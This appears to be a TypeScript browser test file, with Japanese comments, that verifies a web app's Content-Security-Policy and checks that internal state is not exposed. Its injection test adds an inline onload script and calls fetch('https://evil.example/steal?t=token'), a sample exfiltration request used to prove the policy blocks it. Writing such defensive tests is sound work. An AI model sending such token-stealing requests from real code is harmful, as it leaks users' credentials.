// 安全性のテスト：CSP（ページで動かしてよいもの・接続してよい先の制限）と、内部の状態を外から読めないこと
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { test, expect } from './helpers';

const ROOT = fileURLToPath(new URL('../', import.meta.url));

test('index.html の CSP：スクリプトは自分とGoogleのログイン部品だけ、接続先はGoogleのAPIだけ', () => {
  const html = readFileSync(ROOT + 'index.html', 'utf8');
  const csp = /<meta http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(html)?.[1] ?? '';
  const d = Object.fromEntries(
    csp
      .split(';')
      .map(s => s.trim().split(/\s+/))
      .filter(a => a[0])
      .map(([k, ...v]) => [k, v]),
  );
  expect(d['default-src']).toEqual(["'self'"]);
  expect(d['script-src']).toEqual(["'self'", 'https://accounts.google.com/gsi/client']);
  expect(d['connect-src']).toEqual([
    "'self'",
    'https://accounts.google.com/gsi/',
    'https://www.googleapis.com',
    'https://sheets.googleapis.com',
  ]);
  // 画像は自分のファイルと、⊕⊖の画像を表示するための一時的なURL（blob:）だけ
  expect(d['img-src']).toEqual(["'self'", 'blob:']);
  expect(d['object-src']).toEqual(["'none'"]);
  expect(d['base-uri']).toEqual(["'none'"]);
  expect(d['form-action']).toEqual(["'none'"]);
  expect(csp).not.toContain('unsafe-inline');
  expect(csp).not.toContain('unsafe-eval');
  // CSPは、ほかの要素より前（文字コードの指定の直後）に置く
  expect(html.indexOf('Content-Security-Policy')).toBeLessThan(html.indexOf('<link'));
});

test.describe('入り込んだものを止める', () => {
  test.use({ allowCsp: true });

  test('ページに入り込んだ属性のスクリプト・style属性・外部への送信は、CSPで止まる', async ({ app }) => {
    const r = await app.page.evaluate(async () => {
      const w = window as unknown as { __x?: number };
      document.body.insertAdjacentHTML(
        'beforeend',
        '<img src="icon.svg" onload="window.__x=1"><div id="styled" style="color: rgb(255, 0, 0)">x</div>',
      );
      let sent = true;
      try {
        await fetch('https://evil.example/steal?t=token');
      } catch {
        sent = false;
      }
      await new Promise(r => setTimeout(r, 300));
      return { script: w.__x ?? null, color: getComputedStyle(document.getElementById('styled')!).color, sent };
    });
    expect(r).toEqual({ script: null, color: expect.not.stringMatching('rgb\\(255, 0, 0\\)'), sent: false });
    await expect.poll(() => app.csp.join('\n')).toContain('script-src-attr');
    expect(app.csp.join('\n')).toContain('style-src-attr');
    expect(app.csp.join('\n')).toContain('connect-src');
  });
});

test('公開しているページ（localhost以外）では、内部の状態（ログインのトークンなど）を外から読めない', async ({
  device,
}) => {
  const app = await device({ open: false });
  // 別の名前（app.test）で、同じファイルを返す
  await app.page.route('http://app.test/**', route => {
    const p = new URL(route.request().url()).pathname,
      f = p === '/' ? 'index.html' : p.slice(1);
    const type = f.endsWith('.js') ? 'text/javascript' : f.endsWith('.css') ? 'text/css' : 'text/html';
    try {
      return route.fulfill({ body: readFileSync(ROOT + f), contentType: type });
    } catch {
      return route.fulfill({ status: 404 });
    }
  });
  await app.page.goto('http://app.test/');
  await expect(app.page.locator('#library')).toBeVisible();
  expect(await app.listNames()).toEqual(['サンプル（英文3文）']);
  expect(await app.page.evaluate(() => 'SLR' in window)).toBe(false);
});
